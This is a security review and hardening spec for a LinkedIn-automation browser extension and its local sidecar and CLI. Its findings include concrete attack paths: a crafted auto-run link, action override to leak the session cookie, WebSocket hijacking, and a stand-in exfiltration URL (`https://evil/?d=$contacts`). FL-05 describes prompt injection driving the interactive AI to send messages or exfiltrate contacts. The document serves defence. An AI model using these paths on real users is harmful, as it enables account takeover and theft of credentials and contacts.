# FusenLink — Architecture Review & Hardening Spec

*Date: 2026-10-18 · Scope: whole repo (extension background + content + UI, sidecar, CLI, tooling, tests) · Base: `main` @ 6dbfa46 plus the uncommitted work from this session*

This spec consolidates five read-only architecture reviews (sidecar, background service worker, content script/engine, UI, tooling/tests). Every item was checked against the code; duplicates found by more than one review are merged. Items are ordered by priority, then grouped into workstreams at the end.

Each item has an ID (`FL-nn`), the files involved, the problem, a concrete failure scenario, the fix, and acceptance criteria (AC) that a build harness can verify.

**Priority key:** **P0** = exploitable or loses/forges user actions on LinkedIn — fix first. **P1** = real bugs users hit or that silently corrupt data. **P2** = robustness, perf, maintainability. **P3** = cleanup.

---

## Threat model in one paragraph

FusenLink acts *as the user* on LinkedIn: it accepts/denies invitations, sends connection requests and messages, posts comments, and holds the `li_at` session cookie and AI API keys. Untrusted inputs reach it from (a) LinkedIn page content written by other people (DMs, posts, profile text), (b) any web page or local process that can reach `localhost:9333`, (c) remote cohort-sync JSON, and (d) AI model output. The P0 items below are each a path from one of those inputs to an action on the user's LinkedIn account or to their credentials.

---

## P0 — Security & account safety

### FL-01 · Any link can auto-run any playbook (`?__fl-run=`)
- **[REVISED: audit — producers are `ai-panel.js` *and* `content/index.js navigateToInboxAndRunNext` (bulk queue); both must issue nonces.]** **Decision:** allowlist = `star-thread`, `mark-as-other`, `draft-reply` (the only hand-off targets today). Nonces live in `chrome.storage.local` (page JS cannot read extension storage; avoids `storage.session` access-level changes), single-use, 60 s expiry.
- **Files:** `src/content/index.js:322-339` (`checkAutoRunParam`), producer `src/ui/ai-panel.js:427`
- **Problem:** the content script runs whatever playbook id is in `?__fl-run=<id>` — no allowlist, no urlPattern check, no daily limit, no user confirmation. `accept-invites`, `deny-invites`, `bulk-connect` default to `trustLevel: auto`.
- **Scenario:** someone DMs the user `linkedin.com/search/results/people/?keywords=x&__fl-run=bulk-connect`; one click sends up to 50 connection requests to the attacker's chosen search. `…/invitation-manager/?__fl-run=deny-invites` ignores every pending invite.
- **Fix:** the AI panel writes a one-time nonce `{nonce, playbookId, threadUrl, expires}` to `chrome.storage.session` and puts only the nonce in the URL; the content script consumes the nonce (delete-on-read) and refuses anything else. Allowlist the hand-off targets (`star-thread`, `mark-as-other`, `draft-reply`).
- **AC:** a URL with `__fl-run=bulk-connect` (or any id) and no valid nonce does nothing; a nonce works exactly once and expires after 60 s; unit tests cover both.

### FL-02 · Sidecar WebSocket `/ws` is unauthenticated
- **[REVISED: decision, ⚠ close call]** Threat model: a same-user local process can already read `~/.fusenlink/sidecar.token` and the Chrome profile, so it is out of scope; the real attackers are **web pages** (cross-origin WS, DNS rebinding). Browsers set `Origin` and pages cannot forge it. **Decision:** `verifyClient` requires `Origin: chrome-extension://…` (optionally pinned with `FUSENLINK_EXTENSION_ID`) and a localhost `Host`; no pairing-secret UX step. Also (audit) stop flushing the buffered response queue / RUN_TRACE to a socket that isn't the one the request came from **[folds FL-54]**.
- **Files:** `sidecar/server.js:157-197` (WS upgrade bypasses `handleHttp` auth/Host checks)
- **Problem:** whoever connects to `/ws` becomes `extensionSocket` and receives every CLI request (including `aiConfigure` API keys and playbook pushes) and can forge replies. On connect, `reconcileSession` asks it for the session and writes its reply to `~/.fusenlink/session.json`, so `--headless` then logs in with an attacker-supplied `li_at`. The real extension's socket is orphaned.
- **Scenario:** a local process — or a web page (cross-origin WebSockets to localhost are allowed absent Chrome's local-network prompt) — opens `ws://localhost:9333/ws`.
- **Fix:** `verifyClient`: require `Origin: chrome-extension://<id>`, a localhost `Host`, and a pairing secret (first-frame auth or `Sec-WebSocket-Protocol`). The secret is the sidecar token, entered once in the options page and stored in `chrome.storage.local`.
- **AC:** a WS client without the right Origin + secret is rejected before it can become `extensionSocket`; test with a fake client.

### FL-03 · Extension trusts any server on :9333 and any message sender
- **[REVISED: decision]** Server-side HMAC dropped (same threat-model reasoning as FL-02: only a same-user process can bind :9333 while the sidecar is down). Keep the sender **capability tiers**: privileged actions only from extension pages (`!sender.tab`) or the WS bridge. Content scripts get an allowlist; `GET_SESSION` from a content script returns status only, never the cookie **[folds FL-53]**; ~~content `aiRequest` may pass `aiType` but not `systemPrompt`~~ **[REVISED: FL-57 not built — the AI `input` is already free-form, so restricting `systemPrompt` protects nothing, and it would break interactive mode (`INTERACTIVE_SYSTEM_PROMPT`) and playbook-authored `aiCall.systemPrompt`.]** **Critical-path item** (shared dispatch for popup, CLI, content): extra gate = table-driven test of every `MSG.*` × sender tier + `npm run smoke` green.
- **Files:** `src/background/ws-bridge.js:97`, `src/background/index.js:58-61`, `src/background/message-router.js:26` (no `sender` check)
- **Problem:** every WS message and every `chrome.runtime` message is fed to the full router, including `getSession` (raw `li_at`), `aiConfigure` (repoint `baseUrl` → API key leaks in the `Authorization` header), `savePlaybook`, `openTab`, `systemReload`.
- **Scenario:** while the sidecar isn't running, another process binds 9333 and drives the extension. Separately, any content-script context compromised via FL-05 can call `GET_SESSION` / `AI_CONFIGURE`.
- **Fix:** mutual auth on the WS (HMAC challenge with the pairing secret from FL-02). Split the router into capability tiers: privileged actions (`getSession`, `aiConfigure`, `savePlaybook`, `saveSelectors`, `openTab`, `systemReload`, `setSettings`) accepted only from extension pages (`!sender.tab`) or an authenticated WS; content scripts get a narrow allowlist.
- **AC:** table-driven router test asserting each `MSG.*` is accepted/rejected per sender tier.

### FL-04 · Sidecar HTTP body can override the router action
- **Files:** `sidecar/server.js` — `{ action: 'createSequence', ...body }`, `{ action: 'aiRequest', ...body }`
- **Problem:** spreading `body` after `action` lets the caller pick any router action. `POST /api/ai/chat {"action":"getSession"}` returns the raw `li_at`.
- **Fix:** set `action` last, or pick fields explicitly. Combined with FL-03's tiers.
- **AC:** test that a body containing `action` cannot change the dispatched action.

### FL-05 · Interactive AI mode has no trust gate and can exfiltrate
- **[REVISED: was P0 → P1, reason: no shipped playbook uses `trustLevel:'interactive'`; reachable only via a user-authored playbook. Stays in WS-A.]** **Decision:** harden (action allowlist, writes always prompt, linkedin.com-only navigation) rather than hide behind a flag — strictly safer, removes no capability.
- **Files:** `src/content/engine.js` (`runInteractive` ~458-467; gate at ~598 fires only for `REVIEW`), `src/content/actions/ai.js:129-140` (`navigate` cross-origin → `openTab`), `src/background/message-router.js` (`openTab` opens any URL)
- **Problem:** AI-proposed steps run without approval; the model's input includes page text written by other people (prompt injection). It can `typeText`+`click` send, or `navigate` to `https://evil/?d=$contacts`.
- **Fix:** in interactive mode (1) allowlist actions the AI may propose (no `storeData`, `aiCall`, nested `loop`), (2) every write action requires approval regardless of trust level, (3) `navigate`/`openTab` restricted to `*.linkedin.com`.
- **AC:** engine test: an AI turn proposing `navigate` to a non-LinkedIn URL or an unlisted action is rejected; a `click` prompts.

### FL-06 · Approval dialog and injected buttons are clickable by page scripts
- **[REVISED: audit]** Ship together with updating `tests/messaging-playbooks.test.js` (synthetic clicks) to the new test hook. Shadow root is open-mode for the panel host only if tests need it — prefer closed + exported hook. Trusted clicks are verified by `npm run smoke` (Playwright clicks are trusted).
- **Files:** `src/ui/ai-panel.js:85-104`, `src/ui/button-injector.js:83,145`
- **Problem:** plain DOM in linkedin.com — any main-world script (LinkedIn's JS, a third-party tag, an XSS) can `.click()` "Approve all" or "Send" or "Connect All". The review gate and the new `message-person` / `intro-two` **Send** confirmation rely on this dialog.
- **Fix:** render in a closed shadow root and ignore `!event.isTrusted` clicks. Tests drive the dialog through an exported test hook rather than synthetic clicks.
- **AC:** a synthetic `.click()` from page context does not resolve the prompt; a trusted click does.

### FL-07 · `WRITE_ACTIONS` incomplete; approval prompt is uninformative
- **[REVISED: decision]** Add `navigate` and `verifyDropdown` (it clicks) to `WRITE_ACTIONS`. `aiCall`/`storeData` are not LinkedIn writes; prompting on them would add a dialog before every review playbook shows anything — left out (logged as opportunity). Prompt text describes the resolved target.
- **Files:** `src/shared/messages.js:102`, `src/content/engine.js:~606`
- **Problem:** `navigate` (incl. cross-origin `openTab`), `verifyDropdown` (clicks), `storeData`, `aiCall` (sends page data off-device) bypass review mode. The prompt says only `Execute "click" action?`, so users approve blindly.
- **Fix:** add them; describe the resolved target (element text / selector key / URL / text to type) in the prompt.
- **AC:** test that each listed action pauses in review mode; prompt body includes the target description.

### FL-08 · Daily limits are enforced only in the popup, in the wrong unit
- **[REVISED: split]** **Eng part (built):** enforce the *documented* unit (runs per playbook per day, per `options.html`) at one choke point in the background for every entry point (popup, buttons, CLI/WS, scheduler, `__fl-run`), and make the popup count runs, not `processedCount`. **needs-human part:** switching to actions/day changes the meaning of stored limits and their defaults — proposed in the end-of-run report, not built.
- **Files:** `src/ui/popup.js:296,351-357`; bypassed by `message-router.js` `RUN_PLAYBOOK`, injected buttons, scheduler, CLI, `__fl-run`
- **Problem:** N runs × `maxItems` actions per day regardless of limit. The popup sums `processedCount` (items) against limits the options page describes as "runs per day" — one 50-invite run shows "50/3".
- **Fix:** enforce in the background before dispatching **and** in the engine per write (ask background for today's count). Pick one unit — recommend *actions per day* per playbook — and fix the options copy.
- **AC:** with a limit of 5, a CLI run processes at most 5 items and a second run processes 0; covered by an engine + router test.

### FL-09 · Options page grants all-origins host permission
- **[REVISED: was P0 → P1, reason: grant only happens when the user saves a non-cloud AI URL; widens fetch scope, not a direct account/credential path.]**
- **Files:** `src/ui/options.js:197`
- **Problem:** requests `${scheme}://*/*` (every https or http origin) though the comment says "exact origin". Grants the SW credentialed fetch to all sites.
- **Fix:** request `${scheme}://${hostname}/*` (port-less patterns match all ports — likely the real cause of the bug commit 46622be worked around). Verify in Chrome with the TrainLoop gateway (`http://100.83.207.2:3456`).
- **AC:** granted origins after saving an AI config list only the gateway host; AI playbook still works end-to-end.

---

## P1 — Correctness bugs

### FL-10 · Loops can spin forever
- **[REVISED: audit]** Make only *parse* errors throw for `breakIf`/`condition`; runtime-undefined (`$foo.bar` on unset vars) keeps evaluating to falsy, or every playbook's semantics change.
- **Files:** `src/content/engine.js:~699` (`cap = Infinity` when `breakIf` set), `src/content/expression.js:437-440` (parse error → `undefined`)
- **Scenario:** `bulk-connect` hits an email-required modal; `handleInviteModal` returns false, `processedCount` never rises, the loop re-clicks the same Connect buttons every ~2 s forever and `checkSecurity` never fires (it keys off `processedCount`). A typo in a `breakIf` spins forever too.
- **Fix:** always apply a finite default `safetyCap`; add a no-progress guard (N iterations with no change in processed/skipped/DOM count → break with a logged reason); `evaluate` throws on parse errors for `breakIf`/`condition`.
- **AC:** engine tests for both scenarios terminate.

### FL-11 · Write steps fail silently and record false success
- **Files:** `src/content/actions/ai.js` `typeText` (returns if element missing), `actions/dom.js` `click` (no-op on null); `send-message` (`playbooks.js:374-428`) uses `messageInput`/`sendMessageButton`, which don't exist in `linkedin.profile`
- **Problem:** `send-message` logs "Message sent!" and writes `outreach{action:'message_sent'}` without sending anything; that false data feeds sequences/reply logic.
- **Fix:** `typeText`/`click` throw (or set `$lastError` and a `required: true` step field throws) when the target is missing or detached; add the missing keys; validator cross-checks selector keys (FL-16).
- **AC:** running `send-message` against a page without a message box ends with an error, not a success log.

### FL-12 · `harvest-commenters` is entirely broken
- **[REVISED: PARTIAL — the five keys exist in `linkedin.feed`, not in `linkedin.posts` which the playbook uses.]** **Decision:** add the keys to `linkedin.posts` (bump version), keep the playbook on its own registry. **[REVISED during build: `linkedin.posts` already had purpose-built permalink-layout keys (`commenterContainer`, `commenterName`, `commenterProfileLink`, `loadMoreComments`); the playbook now uses those, plus a new `commenterHeadline`. Its load-more loop counts clicks (progress for FL-10's guard) and has `safetyCap: 200`.]**
- **Files:** `src/defaults/playbooks.js:954-1006` vs `src/defaults/selectors.js`
- **Problem:** playbook uses `showMoreComments`, `commentItem`, `commentAuthor*`; registry defines `loadMoreComments`, `commenterContainer`, `commenterName`, `commenterProfileLink`. Always stores 0 contacts.
- **Fix:** align names (bump both versions). Caught going forward by FL-16.
- **AC:** fixture-DOM test extracts commenters.

### FL-13 · `ai-comment` can post to the wrong post
- **Files:** `src/content/actions/dom.js` `find` ignores `step.scopeElement`; `playbooks.js:~1134`
- **Fix:** support `scopeElement` in `find`/`findAll`/`typeText`; scope comment button, input, submit to `$post`.
- **AC:** fixture with two posts; the comment lands in the intended post.

### FL-14 · `ai-draft-post` ignores the topic
- **Files:** `src/defaults/playbooks.js` (`ai-draft-post` first `prompt`), `src/ui/ai-panel.js`
- **Problem:** the prompt has no text field, so `$topic` is the button label ("Draft It") and the AI drafts a post about "Draft It".
- **Status:** prompt text inputs are added on this branch (`inputs` on the `prompt` action); `ai-draft-post` is updated to use them (v3). **AC:** test that the typed topic reaches `aiCall`.

### FL-15 · Recurring alarms are reset on every service-worker wake
- **Files:** `scheduler.js:168`, `sequence-manager.js:195`, `reply-detector.js:42`, `cohort-manager.js:78`
- **Problem:** `chrome.alarms.create` with an existing name cancels and restarts the period. The SW wakes constantly (ws reconnect alarm, LinkedIn tab messages), so hourly schedules and the 6-hourly reply check may never fire.
- **Fix:** `chrome.alarms.get(name)` first; create only if missing or `periodInMinutes` changed.
- **AC:** test: init twice → `alarms.create` called once.

### FL-16 · Playbook validator misses the bugs that matter
- **Files:** `src/shared/playbook-validator.js:112-114`
- **Problem:** rejects a valid `safetyCap`-only loop; doesn't parse expressions; doesn't check selector keys against the playbook's registry (would have caught FL-11, FL-12).
- **Fix:** add expression parsing, selector-key cross-check, and allow `safetyCap`. Run it over all defaults in a test.
- **AC:** `tests/playbook-validator.test.js` validates every shipped playbook against its registry with zero errors.

### FL-17 · Scheduler: duplicate catch-up runs; failures retried on every wake; wrong page
- **[REVISED: PARTIAL — `lastRun` *is* updated on error outcomes via `handleRunResult`; only dispatch failures skip it.]** Also **[folds FL-55]**: `executeScript` re-injects `content.bundle.js` into tabs it didn't create when the first `sendMessage` fails → duplicate listeners; route through the shared dispatch instead.
- **Files:** `scheduler.js:42,45,185,241,297`
- **Problem:** catch-up runs at top level *and* in `onStartup` → two tabs/two runs. `lastRun` updates only on success, so a failing schedule fires on every wake. Scheduled runs don't use `ensurePlaybookPage`.
- **Fix:** single catch-up path; record `lastAttempt` under the schedules lock before dispatch; route scheduled runs through the same dispatch as `RUN_PLAYBOOK` (tab selection + navigation + mid-run guard).
- **AC:** scheduler tests for single dispatch and failure back-off.

### FL-18 · Reply detector marks contacts as replied when they haven't
- **Files:** `src/background/reply-detector.js:88-145`
- **Problem:** any conversation with the contact's name counts — including the thread created by our own first message — so sequences halt after step 1.
- **Fix:** require last sender ≠ self, or message timestamp > `contact.lastMessageAt`.
- **AC:** test with a thread whose only message is ours → not replied.

### FL-19 · Drip sequences never send but pay for AI every hour
- **[REVISED: decision]** Stop the hourly AI calls (generate drafts on demand when a sender exists); the sender itself is a feature → opportunity.
- **Files:** `src/background/sequence-manager.js:188-191,454`
- **Problem:** the alarm discards `processSequences()`'s output; nothing sends `PROCESS_SEQUENCES`/`RECORD_MESSAGE_SENT`; each due contact still costs an AI call hourly.
- **Fix:** decide: either wire a sender (open profile → `send-message` with the drafted text, review mode) or stop calling the AI from the alarm until a sender exists. Recommend the latter now; build the sender as a feature.
- **AC:** with sequences enrolled and no sender, the hourly alarm makes zero AI calls.

### FL-20 · Saving an AI config reports success when it failed
- **Files:** `src/background/message-router.js:211-212`, `src/background/ai-client.js:106-109`, `src/ui/options.js:170-171,403-412`
- **Problem:** router always replies `{success:true}`. E.g. vLLM at `http://192.168.x.x` without a key passes `isValidBaseUrl` but fails the key check → not saved, toast says saved. "Test Connection" persists the unsaved form and skips the permission grant.
- **Fix:** forward `saveConfig`'s result; options shows its error; key-required check uses the same private-host list as `isValidBaseUrl`; Test Connection tests without saving (or goes through save+grant).
- **AC:** router test returns `success:false` with error; options test shows it.

### FL-21 · Pending sidecar requests hang when the extension drops
- **Files:** `sidecar/server.js:143,189-197`
- **Problem:** pending requests aren't rejected on socket close; with the new 30-min `/api/run` timeout a dropped SW hangs the CLI for 30 min. A stale socket's `close` also nulls out a newer live socket (no `ws === extensionSocket` check); a second Chrome profile silently takes over (runs on the wrong LinkedIn account; `session.json` flips between accounts).
- **Fix:** tag pending entries with their socket and reject with 503 on close; abort on HTTP request `close`; guard `if (extensionSocket === ws)`; reject (or key by client id) a second connection and log it.
- **AC:** sidecar tests (needs FL-30) for drop-mid-request and stale-close.

### FL-22 · Extension flaps off the sidecar (MV3 SW suspension)
- **Files:** `src/background/ws-bridge.js:91-170`, `manifest.json`
- **Problem:** idle socket → Chrome kills the SW after ~30 s; `close` handler doesn't run in a dead worker and the reconnect alarm was already cleared, so nothing redials until an unrelated wake. CLI calls in the gap get 503. Observed repeatedly today. `RECONNECT_MIN_MINUTES = 0.1` is clamped to 0.5 by Chrome.
- **Fix:** app-level `{type:'ping'}` from the extension every 20 s (Chrome 116+ keeps the SW alive on WS activity); `"minimum_chrome_version": "116"`; keep a `periodInMinutes: 1` reconnect alarm as backstop; server-side ping/terminate for half-open sockets.
- **AC:** with Chrome idle for 10 min, `/api/health` stays `extensionConnected: true` (manual check via `run` skill).

### FL-23 · Run results get lost; Stop/Status go to the wrong tab
- **Files:** `src/content/index.js:74-77`, `message-router.js:165,181`
- **Problem:** `RUN_PLAYBOOK` is answered only at run end, so any SW death (review-mode waits > 30 s) loses the result; it also replies `status:'complete'` for `already_running`/`not_found`. Stop/Status pick a tab without the playbook id, so they hit the active tab while a scheduled run continues in another.
- **Fix:** ack immediately with `{status:'started', runId}`; content script sends a separate `RUN_COMPLETE` message; background stores `{runId, tabId}` in `storage.session`; Stop/Status target that tab; CLI `run` waits on completion via `/api/logs` or a `/api/run/:runId` endpoint.
- **AC:** router tests for wrong-status cases; Stop reaches the running tab.

### FL-24 · CLI exits 0 on errors
- **Files:** `cli/lib/client.js:50-59`, `cli/bin/fusenlink.js` (`seq create` line ~273, `session status`)
- **Problem:** 401/503/500 resolve as JSON; scripts/cron can't detect failure; `seq create` crashes on `result.steps.length`. The `timeout` option has no `'timeout'` handler, so a stalled socket hangs forever. `client.js` exits at load without a token even for `health`.
- **Fix:** reject on `statusCode >= 400` or `body.error`; `req.on('timeout', () => req.destroy(...))` (except `run`); defer the token check until an authenticated request.
- **AC:** CLI tests against a stub HTTP server: non-2xx → exit 1.

### FL-25 · `dev-reload.js` doesn't work; `test:e2e` tests a stale copy
- **[REVISED: PARTIAL — the contradicting assertion is test 2, not test 4.]**
- **Files:** `dev-reload.js:25,50-55`; `cdp-shell/scripts/test-permission-grant-e2e.js:15-49`
- **Problem:** dev-reload POSTs to a non-existent `/api`, uses `'dev-token'` instead of `~/.fusenlink/sidecar.token`, and watches the `dist/` directory mtime (unchanged by in-place writes). The e2e script pastes an old `requestOriginPermission` (still skips localhost; shipped code doesn't) — its test 4 asserts the opposite of what ships.
- **Fix:** add `POST /api/system/reload` → `systemReload`; reuse `cli/lib/client.js` token loading; watch bundle file mtimes. Export `requestOriginPermission` and import it in the e2e script.
- **AC:** editing `src/` with `npm run dev` + `node dev-reload.js` reloads the extension; e2e imports the real function.

### FL-26 · `launch-chrome.js --headless` can't load the extension
- **Files:** `launch-chrome.js:141-150`
- **Problem:** Playwright `headless: true` without `channel` uses `chromium-headless-shell`, which doesn't support extensions; cookie auth passes but the extension never connects. The launcher's generated token is also never persisted (sidecar treats env tokens as not-new), and the token is printed to logs.
- **Fix:** `channel: 'chromium'`; let the sidecar own token generation/persistence; print the token file path, not the token.
- **AC:** `--headless` run reaches `extensionConnected: true`.

### FL-27 · Malformed or oversized sidecar bodies
- **[REVISED: PARTIAL — a 1 MB limit already exists; it surfaces as 500. Change the status to 413, don't add a second limiter.]**
- **Files:** `sidecar/server.js` `readBody` (~500-507); `src/background/playbook-store.js:404` (`saveSelectors` has no validation)
- **Problem:** bad JSON silently becomes `{}` → `POST /api/selectors/:key` wipes that registry. No body size limit.
- **Fix:** 400 on parse error, 413 above 1 MB, validate registry shape in `saveSelectors`.
- **AC:** sidecar test for each.

### FL-28 · User settings override every playbook's rate tuning
- **[REVISED: decision]** User `maxInvites`/`delayMs` keep overriding the invitation playbooks (`accept-invites`, `deny-invites`, `bulk-connect` — what the settings UI is for); for every other playbook the playbook's values win and the user's `delayMs` is a floor (`max`).
- **Files:** `src/content/index.js:213-217`
- **Problem:** user `maxInvites`/`delayMs` replace every playbook's values: `warm-outreach` maxItems 10 → 50; `ai-comment`/`cohort-engage` delay 3000 → 1500. Weakens rate limiting on the account-sensitive flows.
- **Fix:** apply `maxInvites` only to invite playbooks; `delayMs = max(user, playbook)`.
- **AC:** unit test on the merge.

---

## P2 — Robustness, performance, maintainability

| ID | Area | Problem | Fix |
|---|---|---|---|
| FL-29 | Storage | Collections (`inbox`, `outreach`, `profileReviews`, `contacts`) grow forever; every write rewrites the blob; `lastError` ignored (`data-store.js:44-55,182`, `saveSequences`, `saveSchedules`); 10 MB cap without `unlimitedStorage` → silent data loss reported as success. | Surface `lastError`; cap/rotate collections; consider IndexedDB for contacts/inbox. |
| FL-30 | Sidecar | Untestable: reads token and `listen()`s at module load; zero tests for `sidecar/`, `cli/`, `cdp-shell/`. | Export `createServer({port, token, sessionFile})`; add tests (routing, auth, Host, socket replacement, pending rejection, logs). Add `sidecar/` + `cli/` to coverage. |
| FL-31 | Tests | Coverage on the busiest paths: `message-router.js` 8%, `ws-bridge.js` 16%, `playbook-store.js` 13%, `content/index.js` 0% [REVISED: `ai-panel.js` is 32.5%, not 1%]. | Table-driven router tests per `MSG.*`; content bridge tests. |
| FL-32 | CI | No CI, no lint; committed `dist/` already drifts from `src/` (HEAD's `src/` doesn't reproduce HEAD's `dist/`). | GitHub Actions: `npm ci && npm test && npm run build && git diff --exit-code dist/`. |
| FL-33 | AI client | 120 s fetch timeout outlives the SW's 30 s limit; timeout aborts are misread as config-change aborts and retried (≥ 240 s on a hung endpoint). | Distinguish abort reasons; keep the SW alive during AI calls (FL-22 ping) or stream. |
| FL-34 | Engine | Each run's `SelectorResolver` MutationObserver is never disposed (leak per run). [REVISED: `_perfSteps` reset is moot — a new engine is built per run.] | `resolver.dispose()` in `runPlaybook` `finally`; reset/limit perf steps. |
| FL-35 | Tracing (new) | One runtime message per step incl. `wait`/`log`; forwards element text and AI drafts to the sidecar. | Batch per 250 ms; skip `wait`/`updateProgress` at source; add `settings.traceText: false` to redact values. |
| FL-36 | Interactive | Prompt tells the AI `click.element` is CSS and `find` accepts CSS; handlers accept neither; clicks fail silently. | Align prompt and handlers; report click failures. |
| FL-37 | Locks | Three in-memory lock implementations (`playbook-store.js:12`, `sequence-manager.js:59`, `shared/lock.js`); options/content/ai-panel writes bypass them; cohort sync read-modify-write unlocked. | One `shared/lock.js`; route all writes of a key through its store module. |
| FL-38 [REVISED: P2 → P3, only reachable with empty storage] | Defaults | `getAllPlaybooks` returns the live `DEFAULT_PLAYBOOKS` object when storage is empty; `savePlaybook` mutates it. | `structuredClone` defaults. |
| FL-39 | Cohort | Remote sync spreads `...remote` over local config (can set `mySlug`, `name`); member edits dropped once synced; refetch on every wake; `uploadMyConnections` ignores `response.ok`. | Whitelist shared fields; merge members by LinkedIn URL; throttle; check `ok`. |
| FL-40 [REVISED: P2 → P1, remote cohort JSON → script in an extension page = extension-privilege XSS] | Popup XSS | `esc()` (textContent→innerHTML) doesn't escape `"` but is used in attributes (`popup.js:622`) with **remote** cohort text; `score`/`replyRate` interpolated raw (`:610,:624`). | Build with `createElement`/`textContent`. |
| FL-41 | Sequences | Default timezone `'UTC'` → 8–20 window is midnight–noon for US Pacific. | Default to `Intl.DateTimeFormat().resolvedOptions().timeZone`. |
| FL-42 | Selectors | Duplicated/divergent keys across registries (`connectButton`, `nextPageButton`, `likeButton`, `postText`, `dismissButton`, `security*`). New `loadMoreButton` "show more" strategy is unscoped and could click "…show more" on invitation text. | Shared base registry merged into each; scope `loadMoreButton` to the invitation list. |
| FL-43 | Sidecar API | Methods not enforced (`GET /api/stop`, `GET /api/session/clear` mutate); extension errors returned as HTTP 200; `_requestId` leaks; missing playbook → 200 `{_requestId}`; `/api/data/:collection` not URI-decoded; `traceSeq` resets on restart. | 405 on wrong method; map `{error}` → 4xx/5xx; strip `_requestId`; 404 for missing; decode; include a boot id in `/api/logs`. |
| FL-44 | File perms | `0o600` only applies on create; writes not atomic (`server.js:61,544`, `launch-chrome.js:109`). CORS origin check is a prefix match (`http://localhost.evil.com`). | `chmodSync` + temp-file rename; exact hostname match. |
| FL-45 | Accept/deny | `processedCount` counts clicks, not accepted invites; no `maxItems` break. | Verify card state changed; honor `maxItems`. [REVISED during build: counting fixed; the `maxItems` cap was NOT added — the only source is the user's "Maximum Invites" setting, documented as invitations to *send* per batch, and the user asked accept-invites to keep going through every page.] |

---

## P3 — Cleanup

| ID | Item |
|---|---|
| FL-46 | Delete dead files: root `background.js`, `options.js` (use `storage.sync`, referenced by nothing; `package.json` `"main": "background.js"`), old `spec` (v0.9 product spec), `tutorial/*.md`, `convertIcons.js`, unused `tests/mocks/*.html`. |
| FL-47 | `tests/integration.test.js` is a placeholder (launches Chromium, asserts `true`) and the only user of `puppeteer@21`. Its hang is fixed on this branch; delete it and drop `puppeteer` (the real e2e lives in `cdp-shell/`). `playwright` → devDependencies; align `babel-jest@30` with `jest@29`; `collectCoverage` opt-in via `test:cov`. |
| FL-48 | `tests/setup.js` mocks `storage.sync` and legacy messages; 12 test files hand-roll a `storage.local` fake. Provide one shared in-memory `storage.local`. Several tests use real timers (multi-second). |
| FL-49 | Docs: CLAUDE.md lists a raw JSON editor that doesn't exist, misses CLI commands (`seq`, `session`, `playbook`, `selectors`, `logs`), `cdp-shell/`, `launch-chrome.js`, `dev-reload.js`; CLI help advertises unimplemented `--limit`; DEV.md auto-reload is broken (FL-25). |
| FL-50 | `cdp-shell/` duplicates the CLI under different command names; `test-all-playbooks.js` vs `-v2.js` near-duplicates. Document it, align names, drop v1. |
| FL-51 | UI: injected buttons mimic LinkedIn styling with no FusenLink branding; `button-injector.js:28` puts an unescaped id in `querySelector` (use `CSS.escape`); `ai-panel.js:95` reads `options[0]` when `options` is undefined; a11y (popup tabs are `div`s, links without `href`, dialog lacks `role="dialog"`/focus trap/Escape, toast lacks `aria-live`); `popup.js` (982 lines) — split per tab, dedupe today-count logic (`:236-262` vs `:923-947`). |
| FL-52 | `draft-reply` stores `threadUrl: '$location.href'` — `vars` has no `location`; always undefined. |

---

## Added by the Step 1 audit

| ID | Prio | Item | Disposition |
|---|---|---|---|
| FL-53 | P0 | Content script receives the raw `li_at` (`content/index.js checkSessionCapture` → `GET_SESSION`); the cookie should never leave the background. | Folded into FL-03. |
| FL-54 | P0 | `ws-bridge.js` replays its buffered response queue (may hold a `getSession` reply) and pushes RUN_TRACE to whatever server connects next. | [REVISED: built with FL-21 — the queue only made sense while the sidecar kept requests pending across reconnects.] |
| FL-55 | P1 | Scheduler `executeScript` re-injects `content.bundle.js` into tabs it didn't create → duplicate listeners / double runs. | Folded into FL-17. |
| FL-56 | P3 | `web_accessible_resources: dist/*` for `*.linkedin.com` lets page JS fetch bundle source. | Narrow to the chunk(s) actually loaded by URL. |
| FL-57 | — | Content `aiRequest` accepts an arbitrary `systemPrompt`. | [REVISED: not a vulnerability — `input` is already arbitrary; not built, see FL-03.] |
| FL-58 | P2 | `SET_SETTINGS` (incl. `/api/settings`) writes arbitrary keys unvalidated. | Whitelist known keys + types. |

## Build decisions (Step 2)

| Question | Options | Chosen | Type |
|---|---|---|---|
| FL-01 hand-off allowlist | three hand-off playbooks / any non-auto | three hand-off playbooks | eng |
| FL-01 nonce store | `storage.session` (needs access level) / `storage.local` | `storage.local`, single-use, 60 s | eng |
| FL-02 client auth | pairing secret UX / Origin + Host check / native messaging | Origin `chrome-extension://` + localhost Host, optional `FUSENLINK_EXTENSION_ID` pin ⚠ close call | eng (threat-model) |
| FL-03 server auth | HMAC mutual auth / sender tiers only | sender tiers only | eng |
| FL-05 | experimental flag / harden | harden | eng |
| FL-07 | prompt on aiCall/storeData / writes only | writes only (+ navigate, verifyDropdown) | eng |
| FL-08 unit | runs/day (documented) / actions/day | enforce runs/day now; actions/day → **needs-human** | split |
| FL-12 | switch registry / add keys | add keys to `linkedin.posts` | eng |
| FL-19 | build sender / stop AI calls | stop AI calls; sender → opportunity | eng |
| FL-22 | ping + min Chrome 116 + backstop alarm | yes; `RECONNECT_MIN_MINUTES` 0.5 | eng |
| FL-28 | max() everywhere / per playbook class | invitation playbooks: user wins; others: playbook wins, user delay = floor | eng |
| FL-41 | UTC / host tz | host tz, stored on the sequence at creation | eng |
| FL-43 | strip `_requestId` in extension / sidecar | sidecar | eng |
| FL-46, FL-47 deletions | delete / keep | **needs-human** (deletes files; classifier previously blocked) — non-deleting parts of FL-47 are built | needs-human |

**needs-human (excluded from the autonomous run):** FL-08 actions/day unit, FL-46, FL-47 deletions.

---

## Already resolved on this branch

| Item | Change |
|---|---|
| Accept/deny stop at ~10 invites | Click LinkedIn's **Load more** button (`loadMoreButton` selector, playbooks v3). |
| CLI runs on the wrong page | `ensurePlaybookPage` navigates to `PLAYBOOK_URLS[id]` before running. |
| Run could navigate away the tab you're using / kill a running playbook | Prefer a tab already on the playbook's page; refuse to navigate a tab whose status is `running`. |
| No way to debug playbooks live | `fusenlink playbook/selectors get|push`, `fusenlink logs`, `run --follow` (engine run traces → sidecar ring buffer). |
| `run --follow` unhandled rejection / lost final trace lines | Settled promise + final drain. |
| `/api/run` 30 s timeout while runs continue | 30-min timeout for `/api/run` (see FL-21/FL-23 for the proper fix). |
| `tests/integration.test.js` hangs | Root cause: `browser.newPage()` inside the `beforeAll` hook hangs intermittently under Jest; the page was unused. Removed it and gave the hook a 30 s timeout. Suite green alone ×3, parallel, and in-band (see FL-47 for deleting the placeholder). |
| `prompt` action has no text input (FL-14) | `inputs` on `prompt`; `ai-draft-post` v3 uses it; test asserts the typed topic reaches the AI. |
